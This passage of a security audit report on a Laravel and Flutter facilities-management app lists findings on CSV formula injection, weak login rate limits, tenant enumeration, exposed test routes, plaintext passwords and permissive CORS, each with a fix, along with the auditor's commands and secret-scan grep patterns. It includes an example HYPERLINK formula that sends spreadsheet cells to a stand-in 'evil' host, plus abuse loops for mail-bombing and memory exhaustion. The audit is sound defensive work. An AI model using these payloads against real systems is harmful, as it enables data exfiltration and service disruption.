- **Effort:** S

### SEC-13 Spreadsheet formula (CSV/Excel) injection in data exports
- **Severity:** Medium
- **OWASP:** A03:2021 Injection
- **Location:**
  - `Website/Backend/app/Exports/AssetDataExport.php:57`
  - `Website/Backend/app/Exports/CompanyExport.php:53-58`
  - `Website/Backend/app/Exports/IncidentDataExport.php:60`
  - `Website/Backend/app/Exports/SiteDataExport.php:71`
  - `Website/Backend/app/Exports/WorkPermitDataExport.php:53`
  - Sanitiser: `Website/Backend/app/Exports/SpreadsheetCellValue.php:52-73`
- **Problem:** These exporters build rows from user-entered text (asset names, incident titles and descriptions, company names) and write them with PhpSpreadsheet `fromArray()`. The default value binder treats strings beginning with `=` as **formulas**. `SpreadsheetCellValue::sanitizeString` only strips control characters. The streaming exporters (`StreamingXlsxXml::cellXml`, `inlineStr`) are not affected.
- **Attack scenario:**
  1. A client user creates an incident titled `=HYPERLINK("https://evil/?d="&A2&B2,"Open details")`, or a `WEBSERVICE`/DDE payload.
  2. A manager exports incidents and opens the workbook. The formula runs in Excel, exfiltrating cell data or luring the victim to a phishing page.
- **Fix:** In `SpreadsheetCellValue::forExport`, prefix strings that start with `= + - @ \t \r` with `'`. Alternatively, write every user string with `setCellValueExplicit(..., DataType::TYPE_STRING)` or use the existing streaming `inlineStr` writer for all exports.
- **Effort:** S

### SEC-14 Weak brute-force and abuse protection on authentication endpoints
- **Severity:** Medium
- **OWASP:** A07:2021; API4:2023 Unrestricted Resource Consumption
- **Location:**
  - `Website/Backend/routes/api/v1/api.php:49-56`
  - `Website/Backend/app/Providers/RouteServiceProvider.php:27-50`
  - `Website/Backend/app/Http/Requests/Website/Auth/*` (`password` is only `min:8`)
  - `Website/Backend/app/Http/Middleware/TrustProxies.php:15`
- **Problem:**
  - Login, register, forgot-password, verify-reset-otp and reset-password rely only on the global guest limiter of 60/min per IP. There is no per-account lockout and no `Password::defaults()` policy (no breached-password check).
  - Each `forgot-password` call regenerates the token and sends an email, enabling mail-bombing of any address and burning mail quota.
  - `TrustProxies::$proxies` is null. Behind Cloudflare or a reverse proxy (the code mentions Cloudflare at `Website/Backend/app/Http/Controllers/Dashboard/Sites/SiteController.php:135-137`), `$request->ip()` may be the proxy IP. That would merge all users into one bucket (self-DoS of login) or let distributed attackers bypass it (see Needs confirmation).
- **Attack scenario:**
  1. Credential stuffing against `/auth/login` from a botnet at 60 req/min per IP with no account lockout.
  2. Alternatively, a loop `POST /auth/forgot-password {"email":"ceo@tenant"}` floods the victim with reset mails every second.
- **Fix:**
  - Add named limiters: `RateLimiter::for('login', fn($r) => [Limit::perMinute(5)->by(strtolower($r->email).'|'.$r->ip()), Limit::perMinute(20)->by($r->ip())])`, and the same for forgot/reset/2fa.
  - Lock or slow down per account after N failures.
  - Use `Password::min(10)->uncompromised()`.
  - Configure trusted proxies (Cloudflare ranges) so `ip()` is the client.
- **Effort:** S

### SEC-15 Unauthenticated tenant enumeration and user enumeration
- **Severity:** Medium
- **OWASP:** API3:2023 / A01:2021 (excessive data exposure); A07:2021 (enumeration)
- **Location:**
  - `Website/Backend/routes/api/v1/api.php:50`
  - `Website/Backend/app/Services/SiteService.php:50-58`
  - `Website/Backend/app/Http/Resources/Website/SiteForRegistrationResource.php` (`admin_name`)
  - `Website/Backend/app/Http/Requests/Website/Auth/RegisterRequest.php:30` (`unique:users,email`)
- **Problem:**
  - `GET /api/v1/auth/sites` needs no auth and returns every active site of every customer: name, city, address and the site manager's full name. That is a ready customer list for competitors or social engineering, and feeds SEC-06.
  - `/auth/register` returns "email has already been taken", which confirms whether an email is registered. This undoes the anti-enumeration effort in forgot-password.
- **Attack scenario:** An anonymous attacker calls `GET /api/v1/auth/sites` and gets every client, building location and manager name. They then probe `/auth/register` with candidate emails to build a list of valid accounts to target with SEC-14 or SEC-09.
- **Fix:**
  - Register through a per-tenant invite code or link (site chosen by token), or return only the site matching an exact site code.
  - Drop `admin_name`.
  - Make registration respond the same way for existing emails (send a "you already have an account" email instead).
- **Effort:** S

### SEC-16 Unauthenticated test endpoints left in production routes
- **Severity:** Medium
- **OWASP:** A05:2021 Security Misconfiguration; API9:2023 Improper Inventory Management
- **Location:** `Website/Backend/routes/api/v1/api.php:59-81` (`GET /api/v1/test-notification-mail`), `:84-90` (`GET /api/v1/test-reverb`); `Website/Backend/routes/web.php:22-24` (`/reverb-test` page)
- **Problem:** These routes sit outside any auth group.
  - Each anonymous hit of `test-notification-mail` fires a `NotificationEvent` to `User::first()` (normally the super admin). That writes a DB notification, sends an email and pushes to all devices.
  - `test-reverb` broadcasts on a public channel and reveals the first user's ID in server logic.
- **Attack scenario:** A script hits `GET /api/v1/test-notification-mail` 60 times a minute per IP. The super admin's inbox and phone are flooded, notification tables grow without bound, and mail-provider reputation suffers. The emails come from the legitimate sender, which helps a phishing campaign.
- **Fix:** Delete these routes, or wrap them in `if (app()->environment('local'))` at route-registration time.
- **Effort:** S

### SEC-17 Plaintext passwords and OTPs in email and queue payloads; passwords printed in mobile logs
- **Severity:** Low
- **OWASP:** A02:2021 Cryptographic Failures; A09:2021
- **Location:**
  - `Website/Backend/app/Services/UserService.php:488-499` and `Website/Backend/resources/views/emails/auth/account_activated.blade.php:16`
  - `Website/Backend/app/Services/AuthService.php:156,214` (queued mailables carry the OTP)
  - `Mobile App/tameer_client/lib/features/auth/change_password/change_password_page.dart:36-37`
  - `Mobile App/tameer_client/lib/main.dart:89` (FCM token printed)
- **Problem:**
  - Bulk activation emails a generated password in clear text.
  - All mail is `queue()`d, so the plaintext password or OTP sits serialized in Redis/Horizon job payloads, which the Horizon dashboard can show (see Needs confirmation).
  - The Flutter change-password page `print`s the current and new passwords. Release builds still emit `print` output to logcat.
- **Attack scenario:** Anyone with read access to mailboxes, Redis or Horizon, or device logs (shared or managed technician phones), recovers live passwords.
- **Fix:**
  - Send a one-time "set your password" link (reuse the reset-token flow) instead of a password.
  - Mark mailables containing secrets `ShouldBeEncrypted`.
  - Remove the `print` calls.
- **Effort:** S

### SEC-18 Internal error details returned to clients
- **Severity:** Low
- **OWASP:** A05:2021; A09:2021
- **Location:**
  - `Website/Backend/app/Http/Controllers/Dashboard/Checklists/ChecklistController.php:244`
  - `Website/Backend/app/Http/Controllers/Dashboard/Sites/SiteController.php:164`
  - `Website/Backend/app/Http/Controllers/Dashboard/PpmPlans/PpmPlanController.php:88`
  - `Website/Backend/app/Services/ChunkedImportDispatcher.php:81-87` (stored in the batch, returned by `import-batches/{uuid}`)
  - `Website/Backend/app/Services/WorkOrderPhotoAttachmentService.php:59-61`
- **Problem:** `'Export failed: ' . $e->getMessage()` and similar return raw exception text: SQL errors with table and column names, filesystem paths, and Flysystem messages. This happens even with `APP_DEBUG=false`. (Good: `AssetController::scanQr` correctly gates on `hasDebugModeEnabled()`.)
- **Attack scenario:** A user feeds a malformed filter so the export fails. The 500 body reveals the SQL schema or storage paths, which helps craft further attacks.
- **Fix:** Log with `report($e)` and return a generic message with a correlation ID.
- **Effort:** S

### SEC-19 Permissive CORS and websocket origins, public API docs, unbounded page size
- **Severity:** Low
- **OWASP:** A05:2021; API4:2023; API9:2023
- **Location:**
  - `Website/Backend/app/Http/Middleware/Cors.php:19-26`
  - `Website/Backend/config/cors.php:22`
  - `Website/Backend/config/reverb.php:85,88`
  - `Website/Backend/public/api-docs/openapi.json`
  - `Website/Backend/app/QueryBuilders/BaseQueryBuilder.php:57`
- **Problem:**
  - CORS is `*` on all API routes, so any website can drive the API with a token it obtained.
  - Reverb uses `allowed_origins => ['*']` with no `max_connections`, so connections can be exhausted.
  - The full OpenAPI spec is published in the web root.
  - `paginate(request('per_page'))` has no upper bound: `?page=1&per_page=1000000` on assets or users with eager loads can exhaust PHP memory. Only `filterAssets` and `supervisor/members` clamp the value.
- **Attack scenario:** An authenticated user loops `GET /api/v1/assets?page=1&per_page=1000000` and exhausts php-fpm memory, degrading the service for all tenants.
- **Fix:**
  - Restrict CORS and Reverb origins to the SPA domains.
  - Set `REVERB_APP_MAX_CONNECTIONS`.
  - Serve API docs only in non-production or behind auth.
  - Clamp `per_page` (e.g. `min(max((int) $pp, 1), 100)`) in `BaseQueryBuilder::list`.
- **Effort:** S

### SEC-20 Firebase client configuration committed to git (semi-public by design)
- **Severity:** Low
- **OWASP:** A05:2021
- **Location:** `Mobile App/tameer_client/android/app/google-services.json:18`; `Mobile App/tameer_client/lib/firebase_options.dart:53,61` (Android and iOS API keys, redacted); project `tameeraapp` with a default Storage bucket
- **Problem:** Firebase Android and iOS API keys are identifiers, not secrets. They ship inside every APK/IPA, and committing them is normal. What actually protects the project is:
  - **API-key restrictions** in Google Cloud Console (Android package + SHA-1, iOS bundle ID; limit to FCM Registration and Firebase Installations APIs);
  - **Security Rules** on the default Storage bucket and any Firestore/RTDB;
  - **App Check**.

  The app only uses `firebase_core` and `firebase_messaging`, so with locked-down rules the exposure is small. Sending pushes needs the server's service-account key, which is correctly kept in `.env` (`Website/Backend/config/services.php:35-45`). No `GoogleService-Info.plist` is committed.
- **Attack scenario:** If the key is unrestricted and Storage rules allow public access, anyone can use the key to read and write `tameeraapp.firebasestorage.app` or consume quota.
- **Fix:** Verify and apply key restrictions, deny-all Storage and Firestore rules (the app does not use them), and enable App Check. No need to purge from git.
- **Effort:** S

## Needs confirmation

- **PHP execution under `/storage` (escalates SEC-04 to Critical RCE).** The production nginx or Apache vhost is not in the repo. Check whether `location ~ \.php$` (or Apache mod_php) applies inside `public/storage`. To confirm safely, place a harmless `info.php` containing `<?php echo 1;` in `storage/app/public` on staging and request `/storage/info.php`.
- **Horizon dashboard exposure.** `config/app.php:198` registers `App\Providers\HorizonServiceProvider`, but that file and `config/horizon.php` are git-ignored (`Website/Backend/.gitignore`). The `viewHorizon` gate and route middleware on the server are unknown. If `/horizon` is reachable, queued payloads (plaintext passwords and OTPs, SEC-17) and job controls are exposed. Confirm the gate restricts access to super admins.
- **Production super-admin password (SEC-09).** Confirm whether `seed:super-admin` was used in production and whether the default password was rotated. If not, treat this as Critical and rotate immediately.
- **Real client IP behind the proxy (SEC-14).** Confirm whether nginx sets `REMOTE_ADDR` from `CF-Connecting-IP` (real_ip module). If not, per-IP throttling is effectively global.
- **Host header handling.** `TrustHosts` is disabled (`Website/Backend/app/Http/Kernel.php:17`) and `asset('storage/...')` URLs are persisted in the DB (`Website/Backend/app/Services/WorkOrderPhotoAttachmentService.php:48`, `Website/Backend/app/Http/Controllers/Dashboard/Incidents/IncidentController.php:403`). If nginx forwards arbitrary `Host` headers to Laravel, an uploader can make stored media URLs point at an attacker domain. Check the `server_name` default_server config, or set `ASSET_URL`.
- **PhpSpreadsheet XXE exploitability (SEC-10).** This depends on the server's libxml version and PhpSpreadsheet's libxml loader options. Confirm with a benign external-entity test file on staging, or just upgrade.
- **Firebase key restrictions, Storage and Firestore rules, App Check (SEC-20).** Check these in the Firebase and GCP consoles.
- **Production `.env`.** Confirm `APP_ENV=production`, `APP_DEBUG=false` and `LOAD_TEST_IPS` empty. A whitelisted IP bypasses all rate limits (`Website/Backend/app/Providers/RouteServiceProvider.php:32-35`). `.env.example` ships `APP_DEBUG=true`/`APP_ENV=local`, which is fine for dev but must be overridden.

## Commands run

- `git ls-files | wc -l` → 1529 tracked files.
- `git ls-files | grep -i -E "\.env|secret|credential|\.pem|\.key|google-services|GoogleService|firebase_options|key\.properties"` → only `.env.example`, `google-services.json` and `firebase_options.dart`.
- Secret-pattern grep over all tracked files (AIza, AKIA, private-key headers, sk_live, xox, ghp_, URLs with credentials, `password|secret|token = "..."`) → only Firebase client API keys (2 distinct, redacted) and placeholder examples (`docs/api/openapi.json`, `docs/reverb.md`).
- `git log --all -p | grep` for secret patterns, plus a check of deleted files → the history (3 commits) contains only the same Firebase client keys in the removed `tameer_client-v1`. No private keys and no `.env`.
- `composer audit --locked --format=json` (Website/Backend) → 71 advisories in 13 packages. Highlights: phpspreadsheet 5.4.0 (1 critical, 8 high), laravel/framework 10.50.0 (1 critical, likely unreachable), guzzle 7.10.0, psr7 2.8.0, symfony/mime 6.4.32, phpseclib 3.0.49, league/commonmark 2.8.0.
- `npm audit --package-lock-only --json` (Website/Frontend) → 31 vulnerabilities (2 critical, 19 high, 8 moderate, 2 low). Direct: axios 1.13.5, react-router(-dom) 7.13.0, vite 7.3.1, zod 4.3.6, i18next-http-backend 3.0.2, moment 2.30.1.
- `npm audit --package-lock-only --json` (Website/Backend) → 12 vulnerabilities (9 high, 3 moderate), dev tooling (vite 5.4.21, axios 1.13.6) plus laravel-echo/pusher transitive dependencies.
- Greps to map authorization: `permission:` middleware, `authorizeSiteAccessFor`, `Gate::`, `findFirst(['id'` per controller → 8 controllers act on IDs without scoping; about 13 do it correctly.
- Greps for raw SQL (`whereRaw|selectRaw|orderByRaw|DB::raw`) with interpolated variables → only constant or enum interpolation; user input is always bound.
- Greps for `{!!`, `dangerouslySetInnerHTML`, `Http::`/`curl_init`/`file_get_contents($`, `two_factor_verified_at`, `tokens()->delete`, `getMessage()` → results as cited in the findings.
- `git status --porcelain` → empty (repository untouched).
